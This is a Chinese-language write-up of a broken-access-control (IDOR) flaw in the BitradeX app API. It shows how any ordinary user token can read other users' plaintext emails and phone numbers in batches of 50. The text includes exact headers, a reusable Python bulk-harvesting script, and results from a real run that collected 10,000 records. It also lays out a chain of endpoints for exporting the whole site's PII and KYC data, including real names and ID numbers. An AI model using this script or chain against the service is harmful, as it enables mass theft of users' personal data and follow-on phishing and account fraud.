# BitradeX /v1/user/getUserInfoByIds 批量任意 uid PII 读取（IDOR）

## 归类
对象绑定校验缺失（IDOR / broken access control）+ 批量接口放大 → 知识库归类 `unauthorized`。

## 前置条件
1. 任意普通用户（accountLevel=1）未过期 Bearer accessToken，**无需管理员、无需目标账号**。
2. 必须带的 App 客户端头：
   - `Authorization: Bearer <token>`（建议同带 `token: <同一 token>`）
   - `check_agent: app_traffic`
   - `device: app`
   - `lang: en`、iPhone UA（非必需但更稳）
   - **不需要** `user-id` / `account-id` 头
3. 直连 `https://app.bitradex.mobi`（`app.bitradex.ai` / `www.bitradex.ai` 同后端同实现）。
   本机若配了代理，必须 `requests` 用 `trust_env=False`，curl 用 `--noproxy '*'`，否则 TLS 建链失败。
4. uid 为 11 位数字，可从同站 `GET /v1/invite/public/invite/getUidsByPid?pid=<任意uid>` 批量采集。

## 原始请求
```
GET /v1/user/getUserInfoByIds/56102337725,56357296370,56399728300 HTTP/1.1
Host: app.bitradex.mobi
Authorization: Bearer <普通用户token>
check_agent: app_traffic
device: app
```
（路径里逗号分隔 uid，无空格；单请求最多 50 个。）

## 实测响应（UID/邮箱已脱敏）
```json
{"code":0,
 "data":[
   {"regTime":"2025-02-11 12:27:58","userName":"a***@gmail.com","userId":56102337725},
   {"regTime":"2025-02-17 06:47:24","nickName":"玛卡巴卡","userName":"h***@gmail.com","userId":56357296370},
   {"regTime":"2025-02-18 05:48:40","userName":"l***@gmail.com","userId":56399728300}
 ],
 "msg":"success"}
```
原文 `userName` 为**完整明文登录邮箱或手机号**，无任何 `*` 掩码；同时回 `nickName`、`regTime`、`headImg`（头像直链）。

## 批量放大与实测吞吐
| 项 | 结果 |
|---|---|
| 单请求 uid 数 | 50（实测稳定，约 6000B 响应、50 条记录） |
| 请求数 | 200 次（uid 取自 getUidsByPid 随机样本） |
| 成功率 | 200/200 HTTP 200 `code:0`，**0 失败** |
| 记录数 | 10,000 条 → 9,538 条明文邮箱 + 448 条明文手机 |
| 耗时 | 167.8s（间隔 ~0.7s） |
| 限流 | 无 429 / 无 456 / 无验证码 |
| 全量外推 | 42.3 万用户 ≈ 2 小时 |

## 可复用批量脚本（Python）
```python
import json, time, requests

BASE = "https://app.bitradex.mobi"
TOKEN = "<普通用户 accessToken>"
H = {
    "Authorization": f"Bearer {TOKEN}",
    "token": TOKEN,
    "check_agent": "app_traffic",
    "device": "app",
    "lang": "en",
    "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) "
                  "AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
}
s = requests.Session()
s.trust_env = False           # 关键：绕开本机代理

def chunk(xs, n=50):
    for i in range(0, len(xs), n):
        yield xs[i:i + n]

out, fail = [], 0
for part in chunk(open("uids.txt").read().split()):
    url = f"{BASE}/v1/user/getUserInfoByIds/" + ",".join(part)
    try:
        r = s.get(url, headers=H, timeout=15, verify=False)
        j = r.json()
        if r.status_code == 200 and j.get("code") == 0:
            out.extend(j.get("data") or [])
        else:
            fail += 1
    except Exception:
        fail += 1
    time.sleep(0.7)

with open("userids.jsonl", "w", encoding="utf-8") as f:
    for rec in out:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
print(f"records={len(out)} fail={fail}")
```

## 判据（做 IDOR 结论必做）
1. 用**与路径 uid 无任何关系**的普通用户 token 请求 → HTTP 200、`code:0`。
2. 返回的 `userId` 逐个等于路径中的 uid（参数直接回显）→ 归属校验缺失。
3. `userName` 为明文邮箱/手机 → PII 明文泄露。
4. 无 Authorization → 401/`Token expire.`（说明不是完全匿名，缺陷在**登录后不校验归属**）。
5. 加量到 50 uid/请求、连续 200 请求仍全 200 → 无批量上限、无频率限制。

## 与其他端点串联（全站 PII 导出链）
- `GET /v1/invite/public/invite/getUidsByPid?pid=<任意uid>`：只校验登录态，一次返回该节点伞下全量 uid（实测数十万），是 uid 采集原语。
- `GET /v1/user/getUserInfoByIds/<50 uid>`（本条）：把 uid 换成明文登录邮箱/手机 + 注册时间。**吞吐最高的一环**。
- `GET /v1/user/detail?id=<uid>`：单 uid 补 countryCode、recommendCode/recommendId、authLevel 等字段。
- `GET /v1/user/auth?id=<uid>`：补 `realName` + `cardId`（KYC 实名与完整证件号）。
- 四者组合：**取全量 uid → 批量补邮箱/手机 → 补实名/证件号**，数小时内可产出全站 KYC+PII 数据集。

## 常见失败原因
- `401 Token expire.`：token 缺失或过期（不是权限不足）。
- `403 pls use vpn to access`：漏 `check_agent: app_traffic` 头。
- `code:0` 但 `data` 为空数组 / 少条：其中有 uid 不存在（阴性对照，非接口失效），逐条命中数会小于请求数。
- 连接/TLS 失败：走了本机代理，需 `--noproxy '*'` 或 `trust_env=False`。
- 不要一次塞 >50 个 uid（未验证是否被截断，按 50 分片最稳）。

## 影响
任意注册用户无需任何受害者交互，单条接口即可按 50/请求的速率把全站用户的**明文登录邮箱与手机号**（登录标识，可直接用于撞库验证、钓鱼、SIM 换卡社工）批量导出；配合 user/auth 更可拿到实名与证件号。属于高危批量 PII 泄露。